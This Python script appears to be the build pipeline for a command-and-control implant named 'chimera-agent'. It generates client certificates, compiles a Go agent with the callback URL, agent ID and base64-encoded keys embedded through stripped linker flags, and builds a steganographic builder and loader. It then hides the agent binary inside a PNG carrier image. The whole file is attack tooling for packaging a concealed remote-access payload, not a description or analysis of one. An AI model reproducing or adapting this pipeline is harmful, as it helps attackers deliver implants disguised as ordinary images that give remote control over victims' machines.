import os 
import subprocess 
import base64 

def run_command (cmd ,cwd =None ):
    print (f"[+] Running: {cmd }")
    result =subprocess .run (cmd ,shell =True ,cwd =cwd ,text =True ,capture_output =True )
    if result .returncode !=0 :
        print (f"[-] Error:\n{result .stderr }")
        return False 
    return True 

def main ():
    lhost ="127.0.0.1"
    lport ="8443"
    basename ="agent-B"
    agent_id ="agent-B"


    root_dir =os .getcwd ()
    agent_bin =os .path .join (root_dir ,"bin","agent_payload.bin")
    builder_bin =os .path .join (root_dir ,"bin","stego_builder")
    loader_bin =os .path .join (root_dir ,f"{basename }_loader")
    carrier_img =os .path .join (root_dir ,"assets","carrier.png")
    output_img =os .path .join (root_dir ,f"{basename }.png")

    os .makedirs (os .path .join (root_dir ,"bin"),exist_ok =True )


    print (f"[*] Generating certs for {agent_id }...")
    run_command (f"bash generate_certs.sh {agent_id }",cwd =root_dir )


    print ("[*] Reading certs...")
    with open ("certs/ca.crt","rb")as f :ca =base64 .b64encode (f .read ()).decode ()
    with open ("certs/client.crt","rb")as f :cert =base64 .b64encode (f .read ()).decode ()
    with open ("certs/client.key","rb")as f :key =base64 .b64encode (f .read ()).decode ()

    server_url =f"https://{lhost }:{lport }"
    ldflags =f"-s -w -X chimera-agent/config.CompiledServerURL={server_url } -X chimera-agent/config.CompiledAgentID={agent_id } -X chimera-agent/config.CompiledCACert={ca } -X chimera-agent/config.CompiledCert={cert } -X chimera-agent/config.CompiledKey={key }"


    print ("[*] Building Agent...")
    cmd =f"go build -ldflags \"{ldflags }\" -o \"{agent_bin }\" ."
    if not run_command (cmd ,cwd ="agent"):return 


    print ("[*] Building Tools...")

    if not run_command (f"go build -o \"{builder_bin }\" ./cmd/builder/main.go",cwd ="agent"):return 
    if not run_command (f"go build -ldflags \"-s -w\" -o \"{loader_bin }\" ./cmd/loader/main.go",cwd ="agent"):return 

    if os .path .exists (loader_bin ):
        print (f"[+] Loader created: {loader_bin }")
    else :
        print ("[-] Loader NOT found!")


    print ("[*] Embedding...")
    if not run_command (f"\"{builder_bin }\" -carrier \"{carrier_img }\" -payload \"{agent_bin }\" -out \"{output_img }\""):return 

    if os .path .exists (output_img ):
        print (f"[+] Image created: {output_img }")
    else :
        print ("[-] Image NOT found!")

if __name__ =="__main__":
    main ()
